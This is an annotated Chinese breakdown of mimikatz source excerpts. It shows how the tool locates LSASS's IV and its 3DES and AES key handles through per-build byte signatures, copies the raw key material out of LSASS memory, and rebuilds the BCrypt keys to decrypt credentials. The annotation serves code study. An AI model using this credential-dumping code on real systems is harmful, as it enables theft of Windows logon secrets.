# nt6：LSA 内存加解密（3DES-CBC / AES-CFB）与 BCrypt 密钥对象获取的拆解注释

- 上游位置：`mimikatz/`，即 <https://github.com/gentilkiwi/mimikatz> 提交 `7663c7cad24c964beb4e6601b7559388ac65edd4`，CC BY 4.0（README「Licence」段），作者 Benjamin Delpy（gentilkiwi），取得日期 2026-12-20。
- 对应原文：[上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt6.c](../上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt6.c)、[kuhl_m_sekurlsa_nt6.h](../上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt6.h)。
- 代码围栏内为上游节选，行号指对应原文文件；以 `// 【注】` 开头的整行与行尾 `// 【注】 ...` 为本库补写，其余字符未改动。未编译或运行该源码。
- 适用平台：Vista 及以后（`nt5` 的 RC4 旧路径另见 [上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt5.c](../上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt5.c)，不在本文）。下文按 x64（`_M_X64`）阅读。

## 1. 要复制的三个量：IV、3DES 密钥句柄、AES 密钥句柄

LSASS 在 `lsasrv.dll` 的 `LsaInitializeProtectedMemory` 里初始化了三个全局量：16 字节 IV，以及两个 BCrypt 密钥句柄（一个 3DES，一个 AES）。源码用特征码找到该函数中的指令片段，再从命中点加三个偏移读出这三个引用的“位置”，x64 下是 RIP 相对寻址，需要读出一个 32 位位移再算目标地址。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt6.c:14-25（x64）
BYTE PTRN_WNO8_LsaInitializeProtectedMemory_KEY[]	= {0x83, 0x64, 0x24, 0x30, 0x00, 0x44, 0x8b, 0x4c, 0x24, 0x48, 0x48, 0x8b, 0x0d};
BYTE PTRN_WIN8_LsaInitializeProtectedMemory_KEY[]	= {0x83, 0x64, 0x24, 0x30, 0x00, 0x44, 0x8b, 0x4d, 0xd8, 0x48, 0x8b, 0x0d};
BYTE PTRN_WN10_LsaInitializeProtectedMemory_KEY[]	= {0x83, 0x64, 0x24, 0x30, 0x00, 0x48, 0x8d, 0x45, 0xe0, 0x44, 0x8b, 0x4d, 0xd8, 0x48, 0x8d, 0x15};
KULL_M_PATCH_GENERIC PTRN_WIN8_LsaInitializeProtectedMemory_KeyRef[] = { // InitializationVector, h3DesKey, hAesKey
	{KULL_M_WIN_BUILD_VISTA,	{sizeof(PTRN_WNO8_LsaInitializeProtectedMemory_KEY),	PTRN_WNO8_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {63, -69, 25}},
	{KULL_M_WIN_BUILD_7,		{sizeof(PTRN_WNO8_LsaInitializeProtectedMemory_KEY),	PTRN_WNO8_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {59, -61, 25}},
	{KULL_M_WIN_BUILD_8,		{sizeof(PTRN_WIN8_LsaInitializeProtectedMemory_KEY),	PTRN_WIN8_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {62, -70, 23}},
	{KULL_M_WIN_BUILD_10_1507,	{sizeof(PTRN_WN10_LsaInitializeProtectedMemory_KEY),	PTRN_WN10_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {61, -73, 16}},
	{KULL_M_WIN_BUILD_10_1809,	{sizeof(PTRN_WN10_LsaInitializeProtectedMemory_KEY),	PTRN_WN10_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {67, -89, 16}},
	{KULL_M_WIN_BUILD_11_22H2,	{sizeof(PTRN_WN10_LsaInitializeProtectedMemory_KEY),	PTRN_WN10_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {71, -89, 16}},
	{KULL_M_WIN_BUILD_11_24H2,	{sizeof(PTRN_WN10_LsaInitializeProtectedMemory_KEY),	PTRN_WN10_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {71, -89, 16}},
};
```

【注】三组偏移 `{off0, off1, off2}` 依次是 IV、3DES 密钥引用、AES 密钥引用的字节偏移；负值表示从命中点往回数。例如 Win11 22H2 起是 `{71, -89, 16}`：IV 偏移 71、3DES 偏移 -89、AES 偏移 16。同一特征码 `PTRN_WNO8_LsaInitializeProtectedMemory_KEY` 被 Vista 与 7 共用，靠不同偏移区分；Win10 1507 起改用 `PTRN_WN10_...`（`0x48 0x8d 0x15` 结尾的 `lea rdx, ...` 指令）。特征码是 `lsasrv.dll` 中 `LsaInitializeProtectedMemory` 函数体的几条指令，会随累积更新变化，映射表按构建号硬编码。

## 2. 初始化两个算法提供程序

密钥本身是 BCrypt 对象，需要先用 `BCryptOpenAlgorithmProvider` 建立对应的算法上下文才能导入密钥。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt6.c:55-90（节选，省略错误分支）
NTSTATUS kuhl_m_sekurlsa_nt6_LsaInitializeProtectedMemory()
{
	NTSTATUS status = STATUS_NOT_FOUND;
	ULONG dwSizeNeeded;
	__try
	{
		status = BCryptOpenAlgorithmProvider(&k3Des.hProvider, BCRYPT_3DES_ALGORITHM, NULL, 0);   // 【注】3DES 提供程序
		if(NT_SUCCESS(status))
		{
			status = BCryptSetProperty(k3Des.hProvider, BCRYPT_CHAINING_MODE, (PBYTE) BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);   // 【注】CBC 模式
			if(NT_SUCCESS(status))
			{
				status = BCryptGetProperty(k3Des.hProvider, BCRYPT_OBJECT_LENGTH, (PBYTE) &k3Des.cbKey, sizeof(k3Des.cbKey), &dwSizeNeeded, 0);
				if(NT_SUCCESS(status))
					k3Des.pKey = (PBYTE) LocalAlloc(LPTR, k3Des.cbKey);   // 【注】分配密钥对象缓冲，之后 BCryptGenerateSymmetricKey 用它
			}
		}

		if(NT_SUCCESS(status))
		{
			status = BCryptOpenAlgorithmProvider(&kAes.hProvider, BCRYPT_AES_ALGORITHM, NULL, 0);   // 【注】AES 提供程序
			if(NT_SUCCESS(status))
			{
				status = BCryptSetProperty(kAes.hProvider, BCRYPT_CHAINING_MODE, (PBYTE) BCRYPT_CHAIN_MODE_CFB, sizeof(BCRYPT_CHAIN_MODE_CFB), 0);   // 【注】CFB 模式（注意不是 CBC）
				if(NT_SUCCESS(status))
				{
					status = BCryptGetProperty(kAes.hProvider, BCRYPT_OBJECT_LENGTH, (PBYTE) &kAes.cbKey, sizeof(kAes.cbKey), &dwSizeNeeded, 0);
					if(NT_SUCCESS(status))
						kAes.pKey = (PBYTE) LocalAlloc(LPTR, kAes.cbKey);
				}
			}
		}
	}
	__except(GetExceptionCode() == ERROR_DLL_NOT_FOUND){}
	return status;
}
```

【注】`__try/__except(ERROR_DLL_NOT_FOUND)` 是因为 `bcrypt.dll` 在 XP 上不存在，动态导入失败时抛 `STACK_BUFFER_OVERRUN`/`DLL not found` 异常，捕获后函数返回 `STATUS_NOT_FOUND`，让 `nt6_init` 记住“密钥初始化失败”。`k3Des`/`kAes` 是全局 `KIWI_BCRYPT_GEN_KEY`（`.c:38`），含 `hProvider/hKey/cbKey/pKey` 四个字段。

## 3. `LsaEncryptMemory`：按长度选算法与 IV 长度

`LsaProtectMemory` / `LsaUnprotectMemory` 只是 `LsaEncryptMemory(..., TRUE/FALSE)` 的包装（`.c:116–124`）。真正决定用哪种算法的是缓冲区长度。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt6.c:126-150
NTSTATUS kuhl_m_sekurlsa_nt6_LsaEncryptMemory(PUCHAR pMemory, ULONG cbMemory, BOOL Encrypt)
{
	NTSTATUS status = STATUS_NOT_FOUND;
	BCRYPT_KEY_HANDLE *hKey;
	BYTE LocalInitializationVector[16];
	ULONG cbIV, cbResult;
	PBCRYPT_ENCRYPT cryptFunc = Encrypt ? BCryptEncrypt : BCryptDecrypt;
	RtlCopyMemory(LocalInitializationVector, InitializationVector, sizeof(InitializationVector));   // 【注】每次复制一份 IV，BCrypt 会原地改动它
	if(cbMemory % 8)   // 【注】长度不是 8 的倍数 → AES-CFB
	{
		hKey = &kAes.hKey;
		cbIV = sizeof(InitializationVector);   // 【注】16 字节 IV 全用
	}
	else   // 【注】长度是 8 的倍数 → 3DES-CBC
	{
		hKey = &k3Des.hKey;
		cbIV = sizeof(InitializationVector) / 2;   // 【注】取前 8 字节
	}
	__try
	{
		status = cryptFunc(*hKey, pMemory, cbMemory, 0, LocalInitializationVector, cbIV, pMemory, cbMemory, &cbResult, 0);   // 【注】原地加解密
	}
	__except(GetExceptionCode() == ERROR_DLL_NOT_FOUND){}
	return status;
}
```

【注】MSV1_0 主凭据这类固定长度结构（多为 8 的倍数）走 3DES-CBC，长度任意的口令字符串或 Unicode 串走 AES-CFB；共享同一份 16 字节 `InitializationVector`。选中 AES 时只传 16 字节 IV，即使 CFB 实际只需块大小的 IV，多传的被忽略。`hKey` 是 BCrypt 密钥句柄（`KIWI_BCRYPT_GEN_KEY.hKey`），是第 4 节从 LSASS 内存里的密钥对象用 `BCryptGenerateSymmetricKey` 重建出来的。

## 4. `acquireKeys`：找到三个引用，读出 IV 和两个密钥

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt6.c:152-211（节选，省略 ARM64/IX86 分支）
NTSTATUS kuhl_m_sekurlsa_nt6_acquireKeys(PKUHL_M_SEKURLSA_CONTEXT cLsass, PKULL_M_PROCESS_VERY_BASIC_MODULE_INFORMATION lsassLsaSrvModule)
{
	...
	if(currentReference = kull_m_patch_getGenericFromBuild(PTRN_WIN8_LsaInitializeProtectedMemory_KeyRef, ARRAYSIZE(PTRN_WIN8_LsaInitializeProtectedMemory_KeyRef), cLsass->osContext.BuildNumber))   // 【注】按构建号选特征码与偏移
	{
		aLocalMemory.address = currentReference->Search.Pattern;
		if(kull_m_memory_search(&aLocalMemory, currentReference->Search.Length, &sMemory, FALSE))   // 【注】在 lsasrv.dll 镜像内搜索
		{
			aLsassMemory.address = (PBYTE) sMemory.result + currentReference->Offsets.off0; //iv offset   // 【注】只算到“指令中位移字段”的地址
			...
			if(kull_m_memory_copy(&aLocalMemory, &aLsassMemory, sizeof(LONG)))   // 【注】x64：读出 32 位 RIP 相对位移
			{
				aLsassMemory.address = (PBYTE) aLsassMemory.address + sizeof(LONG) + offset64;   // 【注】目标 = 下一条指令地址 + 位移
				aLocalMemory.address = InitializationVector;
				if(kull_m_memory_copy(&aLocalMemory, &aLsassMemory, sizeof(InitializationVector)))   // 【注】读 16 字节 IV
				{
					aLsassMemory.address = (PBYTE) sMemory.result + currentReference->Offsets.off1; //des offset
					if(kuhl_m_sekurlsa_nt6_acquireKey(&aLsassMemory, &cLsass->osContext, &k3Des, 0))   // 【注】3DES 密钥
					{
						aLsassMemory.address = (PBYTE) sMemory.result + currentReference->Offsets.off2; //aes offset
						if(kuhl_m_sekurlsa_nt6_acquireKey(&aLsassMemory, &cLsass->osContext, &kAes, 0))   // 【注】AES 密钥
						{
							status = STATUS_SUCCESS;
						}
					}
				}
			}
		}
	}
	return status;
}
```

【注】`off1`/`off2` 处的字节是 `mov rcx, qword ptr [rip+disp]` 一类指令，`acquireKey` 的 x64 分支（`.c:243–247`）先读 `LONG offset64` 再算 `地址 + 4 + offset64` 得到存放密钥句柄指针的全局变量地址；随后再解一层指针得到 `KIWI_BCRYPT_HANDLE_KEY`。三层间接：指令 → 全局变量 → 句柄对象 → 密钥对象。

## 5. `acquireKey`：逐层校验 tag 后重建 BCrypt 密钥

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt6.c:220-275（节选，省略 ARM64/IX86）
	if(pOs->BuildNumber < KULL_M_WIN_MIN_BUILD_8)
	{
		taille = sizeof(KIWI_BCRYPT_KEY);   // 【注】Vista/7 的密钥对象布局
		offset = FIELD_OFFSET(KIWI_BCRYPT_KEY, hardkey);
	}
	else if(pOs->BuildNumber < KULL_M_WIN_MIN_BUILD_BLUE)
	{
		taille = sizeof(KIWI_BCRYPT_KEY8);   // 【注】Win8（Blue 之前）
		offset = FIELD_OFFSET(KIWI_BCRYPT_KEY8, hardkey);
	}
	else
	{
		taille = sizeof(KIWI_BCRYPT_KEY81);   // 【注】8.1 及以后
		offset = FIELD_OFFSET(KIWI_BCRYPT_KEY81, hardkey);
	}
	...
			if(kull_m_memory_copy(&aLocalMemory, aLsassMemory, sizeof(PVOID)))   // 【注】读全局变量里的句柄指针
			{
				aLocalMemory.address = &hKey;
				if(kull_m_memory_copy(&aLocalMemory, aLsassMemory, sizeof(KIWI_BCRYPT_HANDLE_KEY)) && hKey.tag == 'UUUR')   // 【注】第一层 tag：句柄对象
				{
					aLocalMemory.address = buffer; aLsassMemory->address = hKey.key;
					if(kull_m_memory_copy(&aLocalMemory, aLsassMemory, taille) && ((PKIWI_BCRYPT_KEY) buffer)->tag == 'MSSK') // same as 8   // 【注】第二层 tag：密钥对象
					{
						pHardKey = (PKIWI_HARD_KEY) ((PBYTE) buffer + offset);
						if(aLocalMemory.address = LocalAlloc(LPTR, pHardKey->cbSecret))
						{
							aLsassMemory->address = (PBYTE) hKey.key + offset + FIELD_OFFSET(KIWI_HARD_KEY, data);
							if(kull_m_memory_copy(&aLocalMemory, aLsassMemory, pHardKey->cbSecret))   // 【注】复制 cbSecret 字节硬密钥
							{
								__try
								{
									status = NT_SUCCESS(BCryptGenerateSymmetricKey(pGenKey->hProvider, &pGenKey->hKey, pGenKey->pKey, pGenKey->cbKey, (PUCHAR) aLocalMemory.address, pHardKey->cbSecret, 0));   // 【注】在本进程重建同算法密钥句柄
								}
								__except(GetExceptionCode() == ERROR_DLL_NOT_FOUND){}
							}
							LocalFree(aLocalMemory.address);
						}
					}
				}
			}
```

【注】两个 tag 是魔数 `'UUUR'`（`KIWI_BCRYPT_HANDLE_KEY.tag`，`.h:39–45`）与 `'MSSK'`（`KIWI_BCRYPT_KEY8.tag`，`.h:10–20`；`KEY81` 同位置，`.h:22–37`）。任一不匹配就不导入，`status` 保持 `FALSE`，`acquireKeys` 返回失败，`acquireLSA` 打印 “Key import” 错误后关掉 LSASS 句柄。三类密钥对象的大小与 `hardkey` 偏移都不同，源码用 `KIWI_BCRYPT_KEY`、`KIWI_BCRYPT_KEY8`、`KIWI_BCRYPT_KEY81` 区分（定义见 `.h:10–45`，`KIWI_HARD_KEY` 见 `kull_m_crypto_system.h`，未随本专题归档）。`BCryptGenerateSymmetricKey` 的 `hKey` 与 `pKey` 是输出：前者是句柄，后者是接受对象缓冲的空缓冲，`cbKey` 是第 2 节 `BCryptGetProperty` 取到的对象长度。

## 参考

- 机制说明：[机制与源码拆解.md](../机制与源码拆解.md) 第 2.4 节。
- 同批注释：[utils-LogonSessionList特征定位.md](utils-LogonSessionList特征定位.md)、[msv1_0-主凭据结构与版本偏移.md](msv1_0-主凭据结构与版本偏移.md)。
- 上游文件校验见 [上游原文/SHA256SUMS.txt](../上游原文/SHA256SUMS.txt)。
